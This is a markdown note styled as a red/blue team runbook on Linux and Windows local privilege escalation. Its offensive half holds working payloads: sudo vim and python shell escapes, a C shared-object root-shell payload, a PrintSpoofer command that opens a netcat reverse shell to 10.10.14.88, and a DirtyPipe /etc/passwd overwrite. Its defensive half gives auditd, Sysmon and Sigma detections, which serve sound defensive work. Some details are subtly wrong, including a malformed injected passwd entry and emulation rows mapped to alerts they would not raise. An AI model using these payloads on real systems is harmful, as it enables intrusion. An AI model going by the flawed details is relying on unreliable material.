---
title: "Local Privilege Escalation Methodologies"
aliases:
  - "Privilege Escalation"
  - "Linux and Windows PrivEsc"
tags:
  - offensive-security/privesc
  - red-team/exploitation
  - blue-team/detection
  - purple-team/validation
  - mitre/t1548.003
  - mitre/t1548.001
  - mitre/t1134.001
  - linux/privesc
  - windows/privesc
color: "#ff0055"
icon: "👑"
flame: "burning-red-inferno"
date_created: 2026-09-26
last_modified: 2026-09-27
status: Tactical Operations Dossier
classification: RESTRICTED // RED_TEAM_LEAD // PURPLE_OPS
cvss_score: 8.8
summary: "Dual-lens privilege escalation runbook covering Linux sudo/SUID breakouts, kernel memory corruption, Windows SeImpersonate named pipe reflection, Auditd telemetry, and Sysmon detection rules."
---

<!-- BREADCRUMB TELEMETRY -->
<div style="font-family: var(--font-monospace); font-size: 11px; color: #4d6980; margin-bottom: 14px; letter-spacing: 0.5px; display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid rgba(0, 245, 255, 0.15); padding-bottom: 6px;">
  <div>
    [[01 - Offensive Security|01 - Offensive Security]] / <span style="color: #ff0055; font-weight: bold;">Privilege Escalation</span>
  </div>
  <div style="display: flex; gap: 10px; font-size: 10px;">
    <span style="color: #ff0055; font-weight: 700;">[RED_TEAM: ATTACK_OPS]</span>
    <span style="color: #00f0ff; font-weight: 700;">[BLUE_TEAM: TELEMETRY_DEFENSE]</span>
    <span style="color: #b026ff; font-weight: 700;">[PURPLE_TEAM: VALIDATION]</span>
  </div>
</div>

<!-- MISSION HUD HEADER -->
<div class="mission-header" style="border-top: 3px solid #ff0055; background: linear-gradient(180deg, rgba(255, 0, 85, 0.08) 0%, rgba(7, 11, 18, 0.95) 100%);">
  <div class="mission-top-strip">
    <span class="mission-id" style="color: #ff0055;">[OPERATIONAL_RUNBOOK // DUAL_LENS_SPEC v6.0]</span>
    <span class="mission-clearance" style="color: #00ff66; border-color: rgba(0, 255, 102, 0.4);">CLEARANCE: RED_TEAM_LEAD // PURPLE_ANALYST</span>
  </div>
  <h1 class="mission-title"><span class="accent-crimson" style="color: #ff0055;">LOCAL PRIVILEGE ESCALATION</span> // <span class="accent-cyan">ROOT &amp; SYSTEM ACCESS</span></h1>
  <div style="color: #8faec5; font-size: 13px; line-height: 1.6;">
    Dual-lens technical blueprint analyzing privilege elevation mechanisms across POSIX and Windows NT architectures. Red team workflows weaponize sudo misconfigurations, SUID shared-object injection, and Windows token impersonation reflection. Blue and purple team workflows deploy kernel Auditd telemetry, Windows Security Event IDs 4672/4673, and production Sigma detection rules.
  </div>
  
  <div class="mission-metrics-row" style="margin-top: 14px;">
    <div class="mission-metric">CURRENT CONTEXT: <strong style="color: #ffd166;">LOW-PRIVILEGE (UID 1000 / IIS)</strong></div>
    <div class="mission-metric">TARGET OBJECTIVE: <strong style="color: #ff0055;">UID 0 (ROOT) / NT AUTHORITY\SYSTEM</strong></div>
    <div class="mission-metric">AUDIT DEFENSE: <strong style="color: #00f0ff;">AUDITD / SYSMON / SIGMA</strong></div>
  </div>
</div>

<!-- DUAL TELEMETRY SPLIT BADGE -->
<div style="display: grid; grid-template-columns: 1fr 1fr; gap: 14px; margin: 18px 0; font-family: var(--font-monospace);">
  <div style="background: rgba(255, 0, 85, 0.06); border: 1px solid rgba(255, 0, 85, 0.35); border-radius: 6px; padding: 12px 16px;">
    <div style="color: #ff0055; font-size: 11px; font-weight: 800; letter-spacing: 1px; margin-bottom: 4px;">🔴 SECTION 01 // RED TEAM OPERATIONS</div>
    <div style="font-size: 11px; color: #8faec5;">Living-off-the-land sudo escapes, SUID hijacking, Windows SeImpersonate named pipe reflection, and DirtyPipe kernel overwrites.</div>
  </div>
  <div style="background: rgba(0, 245, 255, 0.06); border: 1px solid rgba(0, 245, 255, 0.35); border-radius: 6px; padding: 12px 16px;">
    <div style="color: #00f0ff; font-size: 11px; font-weight: 800; letter-spacing: 1px; margin-bottom: 4px;">🔵 SECTION 02 // BLUE &amp; PURPLE TEAM DEFENSE</div>
    <div style="font-size: 11px; color: #8faec5;">Auditd syscall logging, Windows Event IDs 4672/4673, Sysmon process tree forensics, and Sigma token manipulation rules.</div>
  </div>
</div>

<!-- TACTICAL PIPELINE FLOW (ZERO MERMAID) -->
<div class="tactical-pipeline" style="margin: 20px 0;">
  <div class="pipeline-step step-complete">
    <div class="pipeline-step-badge">STAGE 01</div>
    <div class="pipeline-step-title">FOOTHOLD INGRESS</div>
    <div class="pipeline-step-desc">[[01 - Offensive Security/Types Of Shells|Reverse Shell]] (UID 1000)</div>
  </div>
  <div class="pipeline-step step-active">
    <div class="pipeline-step-badge">STAGE 02</div>
    <div class="pipeline-step-title">PERMISSION AUDIT</div>
    <div class="pipeline-step-desc">Sudo -l, SUID, SeImpersonate</div>
  </div>
  <div class="pipeline-step step-pending">
    <div class="pipeline-step-badge">STAGE 03</div>
    <div class="pipeline-step-title">TOKEN / SUID WEAPONIZE</div>
    <div class="pipeline-step-desc">GTFOBins / PrintSpoofer RPC</div>
  </div>
  <div class="pipeline-step step-pending">
    <div class="pipeline-step-badge">STAGE 04</div>
    <div class="pipeline-step-title">SYSTEM SUPREMACY</div>
    <div class="pipeline-step-desc">Interactive Shell UID 0 / SYSTEM</div>
  </div>
</div>

---

# 🔴 SECTION 01 // RED TEAM OPERATIONS & EXPLOITATION

### Sudo NOPASSWD Binary Exploitation & GTFOBins Shell Escapes

The primary entry point for POSIX privilege escalation involves querying the local sudo policy via `sudo -l`. When an administrator provisions execution privileges without credential verification (`NOPASSWD`), specific binaries can be coerced into executing arbitrary shell sub-processes.

```
+───────────────────────────+      sudo -l       +────────────────────────────+
| Low-Privilege Shell       | ─────────────────> | /etc/sudoers Audit         |
| (www-data / dev-user)     |                    | (NOPASSWD: /usr/bin/vim)   |
+───────────────────────────+                    +────────────────────────────+
              │                                                │
              │                                                v
              │                              +────────────────────────────────+
              └────────────────────────────> | GTFOBins Execution Breakout     |
                                             | :!sh -> UID 0 (root)           |
                                             +────────────────────────────────+
```

> [!code-red] OPERATOR_EXECUTION // LINUX SUDO PERMISSION AUDIT & VIM ESCAPE
> ```bash
> # Step 1: Enumerate permitted administrative commands
> sudo -l
> 
> # Step 2: Exploit NOPASSWD vim binary to spawn interactive root shell
> sudo /usr/bin/vim -c ':!/bin/sh'
> 
> # Step 3: Exploit NOPASSWD python interpreter
> sudo /usr/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
> ```

---

### SUID/SGID Permission Abuse & Shared Object Hijacking

Binaries with the Setuid (`u+s`, numeric `4000`) permission bit execute with the effective permissions of the file owner (typically `root`). If an SUID binary relies on relative library paths or unhardened shared objects, attackers can hijack execution via dynamic linker path manipulation or shared library injection.

> [!code-red] OPERATOR_RECON // SUID BINARY RECONNAISSANCE & RPATH HIJACK
> ```bash
> # Locate all root-owned SUID executables across the filesystem
> find / -perm -u=s -type f 2>/dev/null
> 
> # Inspect dynamic dependencies and RPATH/RUNPATH configuration
> readelf -d /usr/local/bin/custom_suid | grep -E 'NEEDED|RPATH|RUNPATH'
> 
> # Trace runtime shared library loading failures to identify injection candidates
> strace -f -e openat /usr/local/bin/custom_suid 2>&1 | grep -E '\.so.*ENOENT'
> ```

When an SUID binary searches for a missing library in a user-writable directory (or if `RPATH` contains a relative path like `.`), compiling a malicious shared library yielding an interactive root shell achieves immediate elevation:

> [!code-red] OPERATOR_PAYLOAD // REFLECTIVE SHARED OBJECT ELEVATION
> ```c
> // Compile payload: gcc -fPIC -shared -o libcustom.so payload.c -nostartfiles
> #include <stdio.h>
> #include <stdlib.h>
> #include <unistd.h>
> 
> static void init(void) __attribute__((constructor));
> void init(void) {
>     if (geteuid() == 0) {
>         setuid(0);
>         setgid(0);
>         system("/bin/bash -p");
>     }
> }
> ```

---

### Windows SeImpersonatePrivilege Named Pipe Reflection (PrintSpoofer & GodPotato)

On Windows Server targets where an attacker gains a web shell under `IIS APPPOOL\DefaultAppPool` or `NETWORK SERVICE`, the account frequently holds `SeImpersonatePrivilege`. This permission allows the service account to impersonate any client token that connects to an authenticated pipe or RPC server.

```
+───────────────────────────+   PrintSpoofer.exe   +────────────────────────────+
| IIS Service Account       | ───────────────────> | Named Pipe Created         |
| (SeImpersonate Enabled)   |                      | \\.\pipe\test\pipe\spoolss |
+───────────────────────────+                      +────────────────────────────+
              │                                                │
              │ Spooler RPC Callback                           v
              └──────────────────────────────────> | Spooler Connects as SYSTEM |
                                                   | DuplicateTokenEx() Hook    |
                                                   | Spawn SYSTEM cmd.exe       |
                                                   +────────────────────────────+
```

> [!code-red] OPERATOR_STAGER // WINDOWS PRINTSPOOFER TOKEN REFLECTION
> ```powershell
> # Verify current process privileges for SeImpersonatePrivilege
> whoami /priv | findstr /i "SeImpersonatePrivilege"
> 
> # Staging PrintSpoofer via SMB or in-memory transfer from [[File Transfer]]
> # Coerce Spooler RPC service to authenticate against attacker-controlled named pipe
> .\PrintSpoofer.exe -i -c "cmd.exe /c whoami > C:\Temp\priv_check.txt"
> 
> # Spawn interactive elevated reverse shell back to operator listener
> .\PrintSpoofer.exe -c "C:\Temp\nc64.exe 10.10.14.88 4444 -e cmd.exe"
> ```

---

### Linux Ring-0 Kernel Memory Corruption Primitives (DirtyPipe CVE-2022-0847)

When configuration audits yield no living-off-the-land avenues, kernel vulnerabilities represent the decisive elevation primitive. Vulnerabilities like **DirtyPipe (CVE-2022-0847)** exploit flaws in Linux pipe buffer flags (`PIPE_BUF_FLAG_CAN_MERGE`), permitting unauthorized overwrite of arbitrary read-only page caches—including `/etc/passwd`.

> [!code-red] OPERATOR_EXPLOIT // DIRTYPIPE PAGE CACHE OVERWRITE
> ```bash
> # Verify vulnerable kernel release (Linux 5.8 through 5.16.11)
> uname -r
> 
> # Weaponize DirtyPipe PoC to inject root user with known password into /etc/passwd
> # Creates backup at /tmp/passwd.bak and restores original after shell execution
> ./dirtypipe /etc/passwd 1 "root:0:0:root:/root:/bin/bash"
> 
> # Switch user directly to newly injected administrative identity
> su root
> ```

---

# 🔵 SECTION 02 // BLUE & PURPLE TEAM DEFENSE

### Linux Auditd System Call Forensics (Setuid & Sudoers Tampering)

To detect privilege escalation attempts on Linux infrastructure, security operations centers configure the Linux Audit subsystem (`auditd`) to capture system calls invoking administrative binaries, modifications to sudoer policies, and anomalous process trees.

> [!code-blue] AUDIT_TELEMETRY // PRODUCTION AUDITD RULES (/etc/audit/rules.d/audit.rules)
> ```bash
> # 1. Monitor modifications to sudoers and security access configurations
> -w /etc/sudoers -p wa -k privesc_sudoers_tamper
> -w /etc/sudoers.d/ -p wa -k privesc_sudoers_tamper
> -w /etc/passwd -p wa -k privesc_passwd_tamper
> -w /etc/shadow -p wa -k privesc_shadow_tamper
> 
> # 2. Monitor execution of Setuid/Setgid binaries by non-root users
> -a always,exit -F arch=b64 -S execve -F euid=0 -F auid>=1000 -F auid!=4294967295 -k suid_elevation
> ```

---

### Windows Event Logging & Sysmon Token Impersonation Indicators

Adversaries abusing `SeImpersonatePrivilege` leave definitive signatures across the Windows Security event stream and Sysmon driver telemetry:

* **Windows Security Event ID 4672 (Special Privileges Assigned):** Triggers when an elevated logon session is initiated, displaying privileges like `SeDebugPrivilege`, `SeImpersonatePrivilege`, and `SeTcbPrivilege`.
* **Windows Security Event ID 4673 (Sensitive Privilege Call):** Fires when an application attempts to call a sensitive privilege API (`PrivilegedServiceAudit`).
* **Sysmon Event ID 1 (Process Creation):** Detects low-privilege parent processes (`w3wp.exe`, `sqlservr.exe`) spawning high-integrity child shells (`cmd.exe`, `powershell.exe`) with `IntegrityLevel: System`.

> [!code-blue] SOC_TELEMETRY // SYSMON XML PROCESS CREATION FILTER
> ```xml
> <Sysmon schemaversion="4.90">
>   <EventFiltering>
>     <RuleGroup name="Privilege Escalation Detection" groupRelation="or">
>       <ProcessCreate onmatch="include">
>         <!-- Detect web server or database spawning interactive command interpreters -->
>         <ParentImage condition="end with">w3wp.exe</ParentImage>
>         <ParentImage condition="end with">sqlservr.exe</ParentImage>
>         <ParentImage condition="end with">httpd.exe</ParentImage>
>         <Image condition="end with">cmd.exe</Image>
>         <Image condition="end with">powershell.exe</Image>
>         <Image condition="end with">PrintSpoofer.exe</Image>
>       </ProcessCreate>
>     </RuleGroup>
>   </EventFiltering>
> </Sysmon>
> ```

---

### Production Sigma Detection Rule: SeImpersonate Token Elevation Heuristics

Deploy this Sigma rule within production SIEM pipelines (Splunk, Elastic, Sentinel) to intercept token abuse tools attempting elevation from service contexts:

> [!code-blue] SIGMA_RULE // PROCESS ELEVATION VIA SUSPICIOUS SERVICE CHILDREN
> ```yaml
> title: Suspicious Service Parent Spawning Elevated Command Shell
> id: 7b84f3e2-8921-4f11-8e7c-a4921b76428d
> status: production
> description: Detects command shells spawned by service processes commonly targeted for token impersonation
> references:
>     - https://attack.mitre.org/techniques/T1134/001/
> author: GHOST_NET Cyber Defense Core
> date: 2026-09-27
> logsource:
>     category: process_creation
>     product: windows
> detection:
>     service_parents:
>         ParentImage|endswith:
>             - '\w3wp.exe'
>             - '\sqlservr.exe'
>             - '\tomcat8.exe'
>             - '\spoolsv.exe'
>     target_shells:
>         Image|endswith:
>             - '\cmd.exe'
>             - '\powershell.exe'
>             - '\pwsh.exe'
>     filter_known_maintenance:
>         CommandLine|contains: 'C:\Program Files\MaintenanceScripts\'
>     condition: service_parents and target_shells and not filter_known_maintenance
> fields:
>     - CommandLine
>     - ParentCommandLine
>     - User
>     - IntegrityLevel
> falsepositives:
>     - Legitimate administrator web administration tools
> level: critical
> ```

---

### Atomic Red Team Purple Emulation Runbook

Execute these Atomic tests to validate whether EDR sensors and SIEM correlation rules properly trigger during adversary privilege escalation attempts:

| Emulation ID | Target MITRE Technique | Emulation Command (Attack Vector) | Expected Defense Artifact |
| :--- | :--- | :--- | :--- |
| **ART-1548-01** | `T1548.003: Sudo Caching` | `sudo -l; sudo vim -c ':!echo AtomicTest'` | Auditd `privesc_sudoers_tamper` |
| **ART-1548-02** | `T1548.001: Setuid Abuse` | `find / -perm -u=s -exec {} \;` | Syslog `suid_elevation` flag |
| **ART-1134-01** | `T1134.001: Token Impersonation` | `.\PrintSpoofer.exe -c "whoami"` | Sysmon Event ID 1 (`w3wp` child) |

---

## 🔗 Neural Synapse Connections
* **Operations Board:** [[01 - Offensive Security/Red Team Operations Board|Kill Chain Phase 04: Privilege Escalation]]
* **Upstream Ingress:** [[01 - Offensive Security/Initial FootHold|Initial Foothold]] | [[01 - Offensive Security/Types Of Shells|Types Of Shells]]
* **Payload Staging:** [[01 - Offensive Security/File Transfer|File Transfer & LOTL Delivery]]
* **Forensic Memory Dumps:** [[00 - Incident Response/Nexus Incident|Nexus Incident Triage]]
* **System Internals:** [[01 - Offensive Security/Linux Process & System Internals Command Map|Linux Process Internals]]
